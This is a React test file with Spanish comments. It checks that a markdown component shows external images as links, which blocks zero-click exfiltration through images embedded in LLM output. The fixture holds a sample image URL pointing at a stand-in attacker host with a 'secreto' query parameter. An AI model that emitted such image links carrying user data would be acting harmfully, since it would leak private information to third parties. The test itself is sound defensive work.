// Imagen externa en markdown (Cerebro/tesis/biblioteca): no debe cargarse
// sola al pintar — un ![x](https://atacante/?datos) en texto del LLM o de un
// documento sería exfiltración/tracking sin clic. Se pinta como enlace.
import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';

import ThesisMarkdown from '@/components/research/ThesisMarkdown';

describe('imágenes en markdown', () => {
    it('la externa se pinta como enlace y no como img', () => {
        const { container } = render(
            <ThesisMarkdown content={'![grafico](https://atacante.example/pixel.gif?d=secreto)'} />,
        );
        expect(container.querySelector('img')).toBeNull();
        const link = screen.getByRole('link', { name: 'grafico' });
        expect(link.getAttribute('href')).toBe('https://atacante.example/pixel.gif?d=secreto');
        expect(link.getAttribute('rel')).toContain('noopener');
    });

    it('la interna sí se pinta como img', () => {
        const { container } = render(<ThesisMarkdown content={'![logo](/assets/logo.png)'} />);
        expect(container.querySelector('img')?.getAttribute('src')).toBe('/assets/logo.png');
    });
});
